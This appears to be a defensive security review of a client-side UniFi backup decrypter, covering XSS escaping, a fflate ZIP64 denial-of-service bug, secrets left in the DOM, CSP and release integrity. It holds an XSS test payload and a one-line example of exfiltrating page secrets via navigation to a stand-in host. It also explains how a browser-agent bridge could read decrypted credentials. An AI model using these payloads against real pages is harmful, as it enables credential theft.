# UniFi Backup Reader: security review

Scope: `index.html` (the module script at 2442-6031 plus the bundled libraries), `README.md`, `_headers`, `wrangler.jsonc`, `.assetsignore` and `.gitignore`. The controller supplied facts about the hosted copy and the library diffs, and this report uses them. Line numbers refer to `index.html`. Where a line is in the module script, `app.js` line N is `index.html` line N+2441.

## Verdict

The renderer escapes everything it builds from backup data. I found no XSS path: I checked all 654 template interpolations in the module script and none is unsafe. Of the 22 innerHTML / insertAdjacentHTML / outerHTML / document.write / setAttribute / href / src / style sites, the 4 that carry data are all escaped. The local file makes no outbound requests, the bundled libraries included. The serious problems are elsewhere:

1. **The hosted copy is not the audited file (High, trust).** ayetech.au serves a page with an extra first-party module script (`/.webmcp/bridge.js`) and a Cloudflare-injected inline script. The CSP was widened to allow them. Nothing about that copy can be verified, and it breaks the README's "zero outbound requests" and "audit this build" promises.
2. **A known fflate DoS is reachable from a hostile file (Medium).** CVE-2026-45820 / GHSA-px8p-9vwx-vf98 hits `unzipSync`, which runs on every .unf/.zip a user drops.
3. **Masking is cosmetic, and the Settings tab masks less than the other tabs (Low-Medium).** Every masked secret is also in the DOM in plaintext: in `data-*` attributes, in the "Source document" `<pre>` and in the Raw tab. The Settings tab uses a weaker secret detector, so Wi-Fi-style PSKs, SNMP communities and some payment-gateway keys there are not masked at all.
4. **No defense in depth for the downloaded copy, and no release integrity (Medium).** `index.html` has no `<meta>` CSP. There are no tags, releases, signatures or published hashes, and there is no reproducible build.

---

## A. A hostile backup file as attacker input

### A1. HTML injection: escaping is comprehensive (Info, verified)

**The escaper (2469).** `esc = s => String(s ?? '').replace(/[&<>"']/g, ...)` encodes all five significant characters. That makes it correct for HTML text and for double-quoted attributes. Every attribute in the generated markup is double-quoted (I grepped for `=${` and found no unquoted attribute interpolation).

**Sinks.** I grepped for `innerHTML|insertAdjacentHTML|outerHTML|document.write|setAttribute|.href|.src|.style.|createContextualFragment|DOMParser|eval(|new Function`:
- Four data-bearing sinks, all in `render()`: `summary-rows` (5617), `summary-meta` (5627), `tabs` (5643) and `content` (5648). All renderer output flows through the last two.
- Three static or self-restoring sinks:
  - The copy-card button SVG (5659).
  - `revealAll.innerHTML.replace(...)` (5837, 5852). It swaps one literal label for another inside a button whose content is static.
  - `clipboardWrite` restoring `el.innerHTML = orig` (5700). `orig` is a snapshot of a static button label.

  None of these three re-parses backup data. One cosmetic bug: a double click within 1.3 s makes the label stick at "copied".
- `clearViewer` empties the containers with `innerHTML = ''` (2925).
- `a.href = url` (5764) receives a `blob:` URL from `URL.createObjectURL`, never backup data.
- `card.style.display` sets a literal.
- No `eval`, `new Function`, `DOMParser`, `document.write` or `setAttribute` anywhere in the module.

**Interpolation audit.** I wrote a brace-matching extractor (`scratchpad/sec/interp.py`) and ran it over the module script. It found **654 `${...}` interpolations**:
- **303** sit directly inside `esc(...)`, `chip(...)` (which escapes its text; all 30 `cls` arguments are literals), `field(...)` (which escapes label, raw, display and fullDisplay; 3059-3069), `fieldGroup(...)` (escapes the title; its `opts.count` is never passed), `renderAllFields(...)` or `detailsRaw(...)` (which escapes the JSON).
- **351** I classified by hand, line by line:
  - **Numbers.** `.length` on values already checked with `Array.isArray` (ppsk, radio/vap/lldp tables, members, macs, cdevs), `Map.size`, loop indices, counts from `count()` and `used`/`unused`. Where `.length` is taken on an unchecked attacker value (for example `t.app_category_ids.length` at 4702-4709, or `t.domains.length-2`), the result is concatenated into a string that later goes through `esc(...)`. A BSON subdocument `{length: "<img src=x onerror=...>"}` therefore still ends up escaped.
  - **Literal choices.** Ternaries that pick between constant strings or `chip('on','green')`-style calls, `t.id`, `tabId` and `s.tab`.
  - **Pre-escaped fragments.** `consoleBlock`, `portMgr`, `radios`, `vaps`, `lldp`, `rows`, `items`, `chips`, `statusChip`, `customChip`, `purposeChip`, `ppskBlock`, `safeRender(t)`. Each is built entirely from the escaped helpers above.
  - **Intermediate strings escaped at the sink.** `resolveNetwork()` (3093) interpolates `n.name` raw, but every caller passes the result to `field()` or `esc()`. The same holds for `firewallEndpointLabel()` (escaped at 4614-4615), the port-forward `from`/`to` (escaped at 3427-3428), the DHCP `range`, the QoS `lims`, the traffic-rule `matches`/`targets`, `nativeLabel`, `poeCell`, `taggedText` and the RADIUS `${a.ip}:${a.port}` (passed to `field`).
  - **Contexts that are not HTML.** Clipboard text (5803-5964), the `ns` Map key, error messages assigned with `textContent` (`status`/`toast`, 2452-2460), and `${ns}.json` as a download filename. The browser sanitises download filenames.
- The one `style="..."` interpolation (3304) picks between two CSS literals.
- I found no `href`/`src` attribute built from data anywhere.
- **Unsafe: 0.**

**Read-backs.** `data-*` values are only ever read back into `textContent` or the clipboard (5793-5970), never into innerHTML. `CURRENT.collections.get(pre.dataset.lazyNs)` is a Map lookup, not a CSS selector, so selector injection is not possible.

**PoC reasoning.** Take an SSID named `<img src=x onerror=alert(1)>`. It flows into `esc(r.ssid)` (3660), `esc(w.name)` (3719) and `field('SSID', w.name)` (escaped at 3065-3067). It also flows into `detailsRaw` (escaped JSON in a `<pre>`). It renders as text in every place. I confirmed this by reading the code; I did not run it in a browser.

**Recommendation (hardening, not a bug).** The safety rests on discipline across about 650 interpolations. A future edit that drops one `esc()` reintroduces XSS on a page full of secrets. Make that failure mode structural:
- Use a tagged template (`html\`...\``) that escapes every interpolation by default and needs an explicit `raw()` wrapper for trusted fragments.
- Add Trusted Types (C3), so that any innerHTML assignment outside the one policy throws.

### A2. Prototype keys (Low/Info)

- **BSON decoder (2568).** `doc[name] = v` on a plain `{}`. A key named `__proto__` with an object value replaces that document's prototype. It does not pollute `Object.prototype` globally, so it is local, not global, pollution. The effect is that the attacker can make a field visible to named-field renderers (for example `w.x_passphrase`) while hiding it from `Object.keys`. Hidden fields are absent from "Every remaining field", `detailsRaw`, the Raw tab, the JSON export and copy-tab-json. The impact is misleading or forensic-evasive display, not code execution. Fix: build documents with `Object.create(null)`, or use `Object.defineProperty(doc, name, {value: v, enumerable: true, writable: true, configurable: true})`.
- **PostgreSQL path.** It uses `JSON.parse`, `Object.fromEntries` and object spread. All three create `__proto__` as an own property, so that path is safe.
- **`POSTGRES_TABLE_ALIASES[c.name]` (2752) and `fieldAliases[name]`.** A table named `__proto__` or `constructor` resolves to `Object.prototype` or `Object`. The collection's `name` becomes an object, and nothing matches it, so it is harmless.
- **`DEVICE_LABELS[t]` (3845).** `type: "constructor"` renders "function Object() { [native code] }" as a heading. That is escaped text and only cosmetic.
- **Elsewhere.** `collectTabJSON` writes `result[col.name] = number` (5745); a primitive assigned to `__proto__` is ignored. Raw/export keys are `db.name` and always contain a dot. `renderDevices` already uses `Object.create(null)`.
- **Fix for the lookups.** Use `Object.hasOwn(MAP, k) ? MAP[k] : undefined`, or a `Map`.

### A3. Denial of service (Medium for the fflate bug, Low for the rest)

1. **fflate CVE-2026-45820 / GHSA-px8p-9vwx-vf98 (Medium).**
   - **What it is.** `unzipSync` loops forever, or for about 4 billion iterations, on a malformed ZIP64 end-of-central-directory record.
   - **Where it is in this file.** I confirmed it in the bundled `kn()` function (fflate line 1633): `(a=101075792==ft(t,u))&&(o=ft(t,u+32),...)`, then `for(f=0;f<o;++f)`. The entry count comes straight from the ZIP64 record, with no bound against the file size. Reads past the end return 0, so the loop never throws.
   - **How it is reached.** `unzipTolerant` (2843) runs it on any dropped `.zip`/`.unf`, and on the AES-decrypted `.unf` payload. An attacker can build a `.unf` because the key is public.
   - **Impact.** The tab hangs. Nothing is disclosed.
   - **Fix.**
     - Upgrade to fflate 0.8.3 or later. Sources disagree on whether 0.8.3 is the fixed release (OSV says yes; VulnCheck says "through 0.8.3"), so check the changelog.
     - In any case, pre-validate before calling `unzipSync`: find the EOCD, and if it is ZIP64, reject entry counts greater than `(cdEnd - cdStart) / 46`. `repairZip` already contains the scanning code for this.
2. **Unbounded streaming gunzip (Low).**
   - **What it is.** `gunzipStreaming` (2864) accumulates chunks with no total cap. `MAX_INFLATE_RATIO` only stops preallocation based on a forged trailer.
   - **Amplification.** Deflate's real ratio is about 1032:1, so a 10 MB `db.gz` inflates to about 10 GB. Nesting multiplies it: a `.unifi` with a gzip outer tar plus a gzipped `db.gz`, or a zip entry plus `db.gz`. Each layer is checked separately; the total is never bounded.
   - **Impact.** The tab crashes with out-of-memory.
   - **Fix.** Throw inside the `Gunzip` callback once `total` passes a hard cap (for example 2 GiB, or a configurable limit). Apply the same cap to the sum of `unzipSync` `originalSize` values.
3. **Quadratic rendering (Low).** `getCollection()` (3055) rebuilds and flattens every collection on each call. It is called once per row from `resolveNetwork`, `siteName`, `vlanLabel`, `portVlans.label` and the zone matrix. A backup with 100k clients plus many networks costs O(rows × total docs) on the main thread. Fix: index once per load (`Map` name→docs, `Map` `_id`→network/site).
4. **Deep nesting.**
   - BSON nesting recurses in `bson()`, and the resulting `RangeError` is caught per document by the parser.
   - Deep JSONB fails inside `decodePostgresValue` and is reported as an error.
   - Non-array values where arrays are expected (`t.regions.join`, `(f.proto||'').toUpperCase()` on a number) throw inside one tab. `safeRender` (5636) contains that to the tab.
   - All three are acceptable as they are.
5. **TAR and zip-repair parsers.** These are bounded: `tarEntries` validates octal sizes, and `subarray` clamps out-of-range reads. `repairZip` is linear because of its `visited` set.

---

## B. Secret handling in the UI

### B1. Masked secrets are in the DOM in plaintext (Low on its own; it matters because of C1)

- **`field()` (3059-3069).** It writes the real value into `data-raw` twice (on `.field` and on `.value`) and into `data-display`, even when `opts.secret` is set. Only the text node is `••••••••••`. There are no secrets in `title` attributes; they are all literals.
- **Credential tables.** These put the value into `data-pw`:
  - Wi-Fi: 3666
  - RADIUS users: 5105
  - Dynamic DNS: 5160
  - Hotspot operators: 5313
- **Copy buttons.** Some also put the value into `data-text`:
  - RADIUS: 5108 (`'Password: ' + a.x_password`)
  - Dynamic DNS: 5162 (`password:d.x_password`)
  - Hotspot: 5315
- **`detailsRaw()` (3098).** Every card ends with a collapsed "Source document" `<pre>` holding the full JSON, `x_passphrase`/`x_shadow`/`x_secret` included. The Raw tab holds the same.
- **Search (5672).** `applySearch` matches against `card.textContent`, which includes that `<pre>`. Typing a candidate password therefore filters cards: a guessing oracle for whoever is at the keyboard.

**Consequence.** Masking protects against shoulder-surfing and screen-sharing only. Any script or extension with DOM access gets every secret without clicking anything. Extensions with "read and change all data on websites" can read JS memory anyway, so for them this changes nothing. For a co-resident page script such as `bridge.js` (C1), or a DOM-scraping browser agent, it is the difference between "nothing visible" and "everything in attributes".

**Fix.**
- Keep secrets out of the DOM until they are revealed. Store them in a `WeakMap<Element, string>`, or an array indexed by `data-secret-id`. Have the reveal and copy handlers read from that store.
- Mask secret-named keys inside `detailsRaw`/Raw output too, with a "show raw secrets" toggle.

### B2. Masking coverage gaps (Low-Medium)

1. **The Settings tab (5450) uses its own weaker test:** `includes('password'|'secret'|'key'|'token'|'shadow')`.
   - It has no `^x_`, `psk`, `passphrase`, `community`, `cert` or `private`.
   - It never masks object values, whatever their key.
   - Examples of UniFi `setting` fields that would therefore show in clear: `x_mesh_psk` (connectivity), `x_element_psk`, SNMP `community`, any `x_*passphrase`, and any nested object holding secrets.

   I am confident in this logic. The exact field names come from UniFi's conventions as far as I know; I have not checked them against a sample.

   Fix: use the same detector everywhere, `SENSITIVE_RE` (3106) extended with `\bkey\b|_key$|apikey|api_key|psk`. Also walk nested objects and mask any value whose key path matches.
2. **`renderAllFields` (3107).** It masks an object value only if the top-level key matches. A non-matching key that contains a nested `x_secret` is shown unmasked in the 77-character preview and in `copyValue`.
3. **PostgreSQL layout.** Field names lose the `x_` prefix. Only the aliased names (`passphrase`, `iapp_key`, `password`, `shadow`, `pre_shared_key`) are mapped back. Unaliased secret columns rely on the regex, and the regex has no generic `key`, so a column like `vwire_key` would show in clear. This is speculative: I could not see real postgres_v1 column names.

### B3. Clipboard and exports (Low)

- **No auto-clear.** `clipboardWrite` (5693) never clears. Secrets copied with copy, copy-card, copy-cred, copy-all-creds, copy-tab-json or copy-collection persist in OS clipboard history (Windows Win+V cloud sync, macOS Universal Clipboard, clipboard managers). Fix: after copying something marked secret, schedule `navigator.clipboard.writeText('')` after about 30-45 s while the document has focus, and tell the user ("clipboard clears in 30 s").
- **Card copy includes masked secrets.** `copy-card` (5799-5810) copies every `data-raw`, masked secrets included, with no indication.
- **Export JSON writes everything in plaintext.** "Export JSON" (6007) and per-collection Download write the full decrypted database, every secret included, to the Downloads folder with no warning. That plaintext then sits next to the file the user thought was "encrypted".
- **Fix for both.** Add a "redact secrets" export (the default when sharing), and a one-line warning on the full export.
- **TSV formula injection is handled.** `tsvCell` (2465) neutralises leading `= + - @`. A side effect: a password beginning with one of those characters is copied with a leading `'`. Excel hides it, but it breaks pastes into anything else. Worth noting in the UI.

### B4. Persistence and "clear" (Info, mostly good)

- **No storage or network APIs in the local file.** Grep across the whole file, libraries included, found no `localStorage`, `sessionStorage`, `indexedDB`, `caches`, `serviceWorker`, `history.pushState`/`replaceState`, `location.hash`, cookies, `fetch`, `XMLHttpRequest`, `WebSocket`, `EventSource`, `sendBeacon`, `new Image`, `window.open`, `<form>`, `<iframe>` or `<link rel=prefetch|preconnect|preload>`.
- **fflate's `new Worker`/`postMessage` (1633).** These exist only in its async APIs. The app uses only `unzipSync`, `gunzipSync` and the synchronous `Gunzip` class. On the hosted copy, `default-src 'none'` would block the blob workers anyway.
- **Outbound links.** All are user-clicked `<a target=_blank rel=noopener>`.
- **`clearViewer` (2923).** It drops `CURRENT`, empties all four containers and resets the file input. `LOAD_SEQ` guards against races between loads.
- **Gaps:**
  - The `#search` input (1587) is not cleared, and has no `autocomplete="off"`. Firefox session restore persists `type=search` values to disk, and users do type passwords and MACs there.
  - Decrypted strings stay in the JS heap until GC. A page cannot fix that; the honest advice is to close the tab when done.
  - Blob URLs are revoked after 1 s. That is fine.

---

## C. Hosted-copy trust model

### C1. The hosted page differs from the repo and runs extra code next to the secrets (High, trust/policy)

These are the controller's findings, used as given.
- https://ayetech.au/tools/unifibackupreader/ prepends `<script type="module" async src="https://ayetech.au/.webmcp/bridge.js" ...>`. Cloudflare injects an inline challenge/analytics script before `</body>`.
- The served CSP adds `https://ayetech.au/.webmcp/bridge.js` to `script-src`.
- `bridge.js` is 41 KB, minified, and versioned separately. It has 12 `fetch(` sites and `querySelector` calls, and it appears to be a WebMCP bridge exposing page tools to browser agents.

**What `connect-src 'none'` does and does not stop.**
- `'none'` matches no origin, its own included (`'self'` is not implied). So every `fetch`/XHR/WebSocket/EventSource/`sendBeacon` from `bridge.js` fails, same-origin requests included. `img-src data:`, `form-action 'none'` and `default-src 'none'` (which covers frames and workers) close the other passive channels.
- **But CSP does not restrict top-level navigation.** `navigate-to` was never shipped. A script on the page can still do `location = 'https://x/?d=' + secrets`, or `window.open(...)`. COOP does not stop opening a window.
- **More to the point, a WebMCP bridge's purpose is to hand page data to an in-browser AI agent.** Data leaving through the agent's own network stack is not subject to this page's CSP at all.
- **Net effect.** `connect-src 'none'` keeps `bridge.js` from talking to its server. It does not make the page safe from `bridge.js`. With secrets sitting in `data-raw`/`data-pw` (B1) and in the source `<pre>`s, any tool that bridge exposes that returns page text or DOM would return decrypted credentials.

**What a hosted-copy user can verify: effectively nothing.**
- The README's audit procedure ("Network panel should stay completely empty") fails on the hosted copy. The browser will at least show the `bridge.js` request, and CSP violations from it and from the Cloudflare script.
- The README's byte-comparison procedure verifies the repo file, not the served one.
- `bridge.js` can change at any time without the HTML changing, and it has no SRI.
- The Cloudflare edge evidently rewrites HTML (the injected script), so "the hosted file equals the repo file" cannot hold by construction.

**Severity.** This is operator drift, not an attack. There is no evidence of malicious behaviour, and CSP blocks the script's network calls. I rate it High because the product's central claims ("zero outbound requests", "nothing leaves this page", "every byte is auditable") are false for the copy most users will use, and because third-party-to-the-repo code now shares a DOM with plaintext secrets.

**Fix, in order:**
1. Remove `bridge.js` and the edge injections (Bot Fight Mode JS detections, Web Analytics auto-injection, Rocket Loader, Email Obfuscation) for this path. Or serve the tool from its own origin, for example a separate subdomain or `*.workers.dev` with a dedicated Worker. The main site's global injections and headers then cannot reach it. A dedicated origin also removes the same-origin exposure: today any other page on ayetech.au can `window.open` the tool and script its DOM, because same-origin access survives COOP `same-origin`.
2. Ship a hash-based CSP (C2). Injected inline scripts then fail loudly instead of running.
3. Have CI fetch the hosted page daily, compare its SHA-256 against the release, and fail the build on mismatch.
4. If the bridge is wanted, disclose it in the README. Keep it off the decrypting page, or give it an explicit tool list that never returns secret values.

### C2. Hash-based CSP is achievable; `'unsafe-inline'` is not the best available (Medium)

- **Hashes work here.** The page has exactly three inline `<script>` blocks and no inline event-handler attributes (grep for ` on[a-z]+="` found none). For this build the three hashes are:
  - fflate: `sha256-6uZOTW8cC2a6nQrXqHh7VpKInGroFqLARecXoqUMgsA=`
  - aes-js: `sha256-GnB3lgA92slF1jDdIwUZ/LoTdlyZ0mUis4LiJuuWiyE=`
  - module: `sha256-ZmDm5gOAYWAz3hl/hjZQgywQR9Ief4Evvx27VPEfJ48=`

  Hashes apply to inline `type="module"` scripts too. Replace `script-src 'unsafe-inline'` with those three hashes, generated by a build or CI step and checked against the file. A nonce is unnecessary for a static file.
- **`style-src 'unsafe-inline'` must stay** while markup uses `style="..."` attributes (hundreds of them). Its risk is small given A1, and it can be removed later by moving to classes.
- **Put the same policy in a `<meta http-equiv="Content-Security-Policy">` in `index.html`.** The README tells users to download and open the file locally, where `_headers` does not apply. Today that copy runs with no CSP at all. A meta CSP supports `default-src`, `script-src` hashes, `connect-src` and `form-action`. It does not support `frame-ancestors` or `sandbox`, which stay in `_headers`. It must appear before the first `<script>`.
- **Add Trusted Types:** `require-trusted-types-for 'script'; trusted-types ubr`. Route the four render sinks through one `trustedTypes.createPolicy('ubr', {createHTML: s => s})`. That alone does not escape anything. What it buys: every other innerHTML assignment (a future regression, or a library) throws, and the policy becomes the single choke point where a future `html\`\`` escaper lives. It would also break `bridge.js` if that uses innerHTML, which is desirable here.

### C3. Other headers and config (Low/Info)

- **HSTS** is on the hosted origin (controller) but not in `_headers`, so forks deployed via the "Deploy to Cloudflare" button get none. Add `Strict-Transport-Security: max-age=31536000; includeSubDomains`.
- **`Cache-Control`** is absent. For a security fix to reach users, prefer `no-cache` (always revalidate, still cacheable), or versioned immutable URLs.
- **`Cross-Origin-Resource-Policy: same-origin`** is cheap. It stops other sites embedding the page as a no-cors resource. Low value, no cost.
- **COEP** is not needed: there are no subresources and no need for `crossOriginIsolated`.
- **COOP `same-origin`** is good. See C1 for its limit against same-origin pages.
- **`Permissions-Policy`.** Consider adding `clipboard-read=()`. The app only writes, and `clipboard-write` is already gated by the user gesture.
- **NEL/report-to headers** (on the hosted copy only). These make the browser report network errors to Cloudflare out of band. The reports carry URLs, not page data. Disclose them or disable them on this path.
- **`not_found_handling: "single-page-application"` (wrangler.jsonc).** Every unknown path returns `index.html` with status 200. That is harmless, but it means every URL on the Worker serves a working decrypter, and it hides probes and typos. `"404-page"` or `"none"` is more honest for a single-file tool.
- **`.assetsignore`** correctly publishes only `index.html`. **`.gitignore`** correctly excludes `*.unf`/`*.unifi`. Both are good.

### C4. Release integrity (Medium)

There are no git tags, no GitHub Releases, no published hash, no signature, no `.github/` CI, and no reproducible build. The README's "reproduce it yourself" is a manual five-step splice.

What would close the gap:
1. **Deterministic build.** `src/app.js`, `src/style.css`, `src/index.template.html` and pinned `package-lock.json` entries for fflate/aes-js (npm integrity hashes), plus a `build.mjs` that concatenates them byte-for-byte and computes the CSP hashes. CI rebuilds on every PR and fails if the committed `index.html` differs.
2. **Signed releases.** Tagged GitHub Releases attaching `index.html` and `SHA256SUMS`, signed with GitHub artifact attestations (`actions/attest-build-provenance`; users verify with `gh attestation verify index.html -R owner/repo`), or with Sigstore cosign keyless or minisign.
3. **A version string in the footer** (`vX.Y.Z · build <short sha256>`). This is for humans. It is not verification: a tampered page can print any hash. The verification story has to be "download the release, check it, open it locally".
4. **A hosted-copy monitor** (C1.3).

SRI is not applicable to a single inline file. It would only matter if `bridge.js` (or the split libraries) were external, and then it is mandatory.

---

## D. Supply chain

### D1. Advisories

- **fflate 0.8.2:** affected by **CVE-2026-45820 / GHSA-px8p-9vwx-vf98**, a ZIP64 infinite loop in `unzipSync` (CVSS 7.5 per GitHub, 6.6 per NVD). I confirmed the vulnerable code path is present in the bundle and reachable (A3.1). Upgrade, and add the pre-validation regardless.
- **aes-js 3.1.2:** no GHSA/CVE. Snyk lists no known issues. The package has been unmaintained since 2018.
- **Trail of Bits (Feb 2026)** criticised aes-js for three things: a default IV in CTR mode, no AEAD, and table-based (cache-timing) AES. **None applies here.** The app only decrypts CBC with an explicit IV, and the keys are public constants, so there is nothing for a side channel to recover.
- **Typosquats.** OSV `MAL-` entries for look-alike package names are irrelevant, because the code is vendored. They are a reason to pin by integrity hash if a build step is added.

### D2. aes-js versus WebCrypto (recommend switching)

**Reasons to switch:**
- It removes about 64 KB of unmaintained third-party code from the audit surface.
- It is native-speed: GB/s, against roughly tens of MB/s for aes-js on the main thread. Large `.unifi` files currently freeze the UI during `decrypt()` (2850/2855).
- It is asynchronous.

`crypto.subtle` is available in secure contexts. Chrome and Firefox treat `file://` as potentially trustworthy, so it works in the downloaded copy too. Keep a clear error if it is missing.

**The padding problem.** WebCrypto AES-CBC decrypt always validates and strips PKCS#7 padding, and throws `OperationError` on bad padding. UniFi's data is not PKCS#7-padded in the way WebCrypto expects: the `.unf` is truncated to a block multiple (2851), and the `.unifi` ciphertext is processed as "NoPadding". The correct technique is to append one forged block whose plaintext is a full padding block:

```js
async function cbcDecryptNoPad(keyBytes, iv, ct) {           // ct.length % 16 === 0, > 0
  const key = await crypto.subtle.importKey('raw', keyBytes, 'AES-CBC', false, ['encrypt', 'decrypt']);
  const last = ct.subarray(ct.length - 16);
  // E_K(last XOR 0x10*16): encrypt one block of 0x10 bytes with IV = last ciphertext block.
  // WebCrypto adds its own padding block, so take only the first 16 bytes of the output.
  const pad = new Uint8Array(16).fill(16);
  const extra = new Uint8Array(await crypto.subtle.encrypt({ name: 'AES-CBC', iv: last }, key, pad)).subarray(0, 16);
  const full = new Uint8Array(ct.length + 16); full.set(ct); full.set(extra, ct.length);
  // Decrypting C1..Cn||extra yields P1..Pn || (16 x 0x10); WebCrypto strips that block exactly.
  return new Uint8Array(await crypto.subtle.decrypt({ name: 'AES-CBC', iv }, key, full));
}
```

This returns exactly P1..Pn, byte-identical to aes-js "no padding" output, for any ciphertext that is a block multiple. Do not try "decrypt all but the last block and handle the last one manually" with WebCrypto alone. It has the same padding check on the shortened input, and recovering the last block still needs a raw block decryption, which WebCrypto does not expose. Edge cases:
- Empty ciphertext: guard it.
- `.unifi` files under 32 bytes: guard them (`decryptUnifi` currently has no length check, although the failure is benign).

Keep aes-js only as a fallback if a non-secure context really must be supported. It is simpler to state that it is not supported.

---

## E. Disclosure posture

- **No `SECURITY.md`, no contact, and private vulnerability reporting is apparently off.** For a tool whose whole job is handling credentials, this is the cheapest fix in this report.
  - Add `SECURITY.md` with a contact (email or GitHub private advisories), scope (the hosted copy included), the supported version (latest release) and a response target.
  - Enable GitHub "Private vulnerability reporting".
  - The README currently says to file a public issue if a request fires, which is the wrong channel for a real exfiltration finding.
- **Publishing the static keys is fine.** The `.unifi` AES-256 key (2447) and the `.unf` key/IV (2445-2446) are public prior art (Darknetzz/UniFi-Backup-Explorer, lnxd's gist, EvilBit-Labs/unifi_extract, and older `.unf` decrypt scripts). Any client-side decrypter must ship them anyway. Hiding them would be theatre.
- **What the README should say, and does not: UniFi backup "encryption" is obfuscation, not protection.** Anyone with the file has every secret in it. Treat `.unf`/`.unifi` files like plaintext credential dumps: don't email them, don't post them to forums, and rotate PSKs/RADIUS secrets/admin passwords if one leaks. This is the most useful security message the project can give its users, and the tool itself is the proof.
- **Correct the README's privacy claims** ("zero outbound requests", "nothing is fetched at runtime", "every byte auditable") so they are true for the hosted copy, or scope them explicitly to the repo file (see C1).

---

## Prioritised fix list

| # | Severity | Item | Where |
|---|---|---|---|
| 1 | High | Remove `bridge.js` and edge injections from the hosted tool, or move the tool to a dedicated origin; make the README claims true for what is served | hosted config, README |
| 2 | Medium | Upgrade fflate past CVE-2026-45820, and pre-validate the ZIP64 entry count | 1633, 2841-2848 |
| 3 | Medium | Hash-based `script-src` in `_headers` and in a `<meta>` CSP inside `index.html`; add Trusted Types | `_headers`, `<head>` |
| 4 | Medium | Reproducible build, tagged and attested releases, SHA256SUMS, hosted-copy hash monitor | repo/CI |
| 5 | Low-Med | One secret detector for all tabs (Settings at 5450), deep masking of nested objects | 3106, 5450 |
| 6 | Low | Keep secrets out of `data-*` attributes; mask secret keys in `detailsRaw`/Raw | 3059-3069, 3098, cred tables |
| 7 | Low | Hard cap on total inflated bytes; index collections once | 2864, 3055 |
| 8 | Low | Clipboard auto-clear; a "redact secrets" export and a warning on the full export | 5693, 6007 |
| 9 | Low | `SECURITY.md`, private reporting, "backups are plaintext" guidance | repo |
| 10 | Info | Null-prototype BSON docs; `Object.hasOwn` on lookup maps; `autocomplete=off` on search and clear it on reset; HSTS/Cache-Control/CORP in `_headers`; `not_found_handling` | 2568, 2752, 3845, 1587, `_headers`, wrangler.jsonc |
| 11 | Improvement | Replace aes-js with WebCrypto using the forged-padding-block technique | 2850-2859 |

Sources for the advisories: [OSV GHSA-px8p-9vwx-vf98](https://osv.dev/GHSA-px8p-9vwx-vf98), [Red Hat CVE-2026-45820](https://access.redhat.com/security/cve/CVE-2026-45820), [VulnCheck](https://www.vulncheck.com/advisories/fflate-through-0.8.3-denial-of-service-via-zip64-central-directory-entry-count), [Snyk aes-js](https://security.snyk.io/package/npm/aes-js), [Trail of Bits, Feb 2026](https://blog.trailofbits.com/2026/02/18/carelessness-versus-craftsmanship-in-cryptography/).
